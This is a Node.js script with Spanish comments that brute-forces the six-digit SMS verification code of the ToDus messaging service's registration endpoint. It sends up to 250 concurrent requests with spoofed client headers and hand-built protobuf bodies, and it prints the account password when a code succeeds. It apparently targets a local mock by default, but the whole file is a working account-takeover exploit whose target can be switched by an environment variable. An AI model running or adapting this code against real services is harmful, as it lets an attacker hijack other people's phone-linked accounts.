// brute.js — solo register, sin reserve, contra un número.
// Uso local:   node brute.js [number] [target]
// Uso Render:  TARGET=http://todus-mock:8080 node brute.js
//
// Env:
//   TARGET  URL del mock (default http://127.0.0.1:8080)
//   NUMBER  número (default 5350321300)
//   CONC    concurrencia (default 250)
//   START   código inicial (default 0)
//   END     código final inclusive (default 999999)

const TARGET = process.argv[3] || process.env.TARGET || "http://127.0.0.1:8080";
const NUMBER = process.argv[2] || process.env.NUMBER || "5350321300";

const CONC  = parseInt(process.env.CONC  || "250", 10);
const START = parseInt(process.env.START || "0", 10);
const END   = parseInt(process.env.END   || "999999", 10);

const HEADERS = {
  "Content-Type": "application/octet-stream",
  "X-Requested-With": "XMLHttpRequest",
  "User-Agent": "ToDus 2.0.0 Auth",
  "Origin": "https://web.todus.cu",
  "Referer": "https://web.todus.cu/",
  "Accept": "*/*",
};

function varint(n) {
  const out = [];
  while (n > 0x7f) {
    out.push((n & 0x7f) | 0x80);
    n >>>= 7;
  }
  out.push(n & 0x7f);
  return Buffer.from(out);
}

function sf(field, str) {
  const b = Buffer.from(str, "utf8");
  return Buffer.concat([
    Buffer.from([(field << 3) | 2]),
    varint(b.length),
    b,
  ]);
}

function randToken() {
  const crypto = require("crypto");
  const b = crypto.randomBytes(16);
  b[6] = (b[6] & 0x0f) | 0x40;
  b[8] = (b[8] & 0x3f) | 0x80;
  return b.toString("hex");
}

function parseFields(buf) {
  const out = {};
  let i = 0;
  while (i < buf.length) {
    const [key, n1] = readVarint(buf, i);
    if (n1 === 0) break;
    i += n1;
    const field = key >>> 3;
    const wire = key & 0x7;
    if (wire !== 2) break;
    const [len, n2] = readVarint(buf, i);
    if (n2 === 0) break;
    i += n2;
    if (i + len > buf.length) break;
    out[field] = buf.slice(i, i + len).toString("utf8");
    i += len;
  }
  return out;
}

function readVarint(buf, start) {
  let v = 0, shift = 0, i = start;
  while (i < buf.length) {
    const c = buf[i];
    v |= (c & 0x7f) << shift;
    i++;
    if ((c & 0x80) === 0) return [v, i - start];
    shift += 7;
  }
  return [0, 0];
}

const CLIENT_TOKEN = randToken();

async function tryRegister(code) {
  const body = Buffer.concat([
    sf(1, NUMBER),
    sf(2, CLIENT_TOKEN),
    sf(3, code),
  ]);
  const res = await fetch(`${TARGET}/v2/auth/users.register`, {
    method: "POST",
    headers: HEADERS,
    body,
  });
  const buf = Buffer.from(await res.arrayBuffer());
  return { status: res.status, body: buf };
}

(async () => {
  console.log(`Target:      ${TARGET}`);
  console.log(`Number:      ${NUMBER}`);
  console.log(`ClientToken: ${CLIENT_TOKEN}`);
  console.log(`Range:       ${String(START).padStart(6, "0")}..${String(END).padStart(6, "0")}`);
  console.log(`Concurrency: ${CONC}`);
  console.log();

  const t0 = Date.now();
  let done = 0, failed = 0, hit = null;
  let timeouts = 0, netErrors = 0;
  const inFlight = new Set();

  for (let i = START; i <= END && !hit; i++) {
    const code = String(i).padStart(6, "0");
    const p = tryRegister(code)
      .then((r) => {
        done++;
        if (r.status === 200) {
          hit = code;
          const fields = parseFields(r.body);
          console.log(`\nHIT code=${code} passwd=${fields[1] || ""}`);
        } else if (r.status === 401) {
          if (done % 10000 === 0) {
            const dt = (Date.now() - t0) / 1000;
            console.log(`[${done}] ${dt.toFixed(1)}s (${(done / dt).toFixed(0)} req/s) last=${code}`);
          }
        } else {
          failed++;
          if (failed <= 10) {
            console.log(`status=${r.status} code=${code} body=${r.body.toString("utf8")}`);
          }
        }
      })
      .catch((e) => {
        failed++;
        if (/timeout|abort/i.test(e.message) || e.name === "AbortError") {
          timeouts++;
        } else {
          netErrors++;
        }
        if (failed <= 10) console.log(`error code=${code}: ${e.message}`);
      });

    inFlight.add(p);
    p.finally(() => inFlight.delete(p));
    if (inFlight.size >= CONC) await Promise.race(inFlight);
  }
  await Promise.all(inFlight);

  const dt = (Date.now() - t0) / 1000;
  console.log();
  console.log("=== RESUMEN ===");
  console.log(`Intentos:   ${done}`);
  console.log(`Fallidos:   ${failed}`);
  console.log(`Timeouts:   ${timeouts}`);
  console.log(`Net errors: ${netErrors}`);
  console.log(`Tiempo:     ${dt.toFixed(2)}s`);
  console.log(`Throughput: ${(done / dt).toFixed(0)} req/s`);
  console.log(`HIT:        ${hit || "ninguno"}`);
})().catch((e) => {
  console.error("error:", e);
  process.exit(1);
});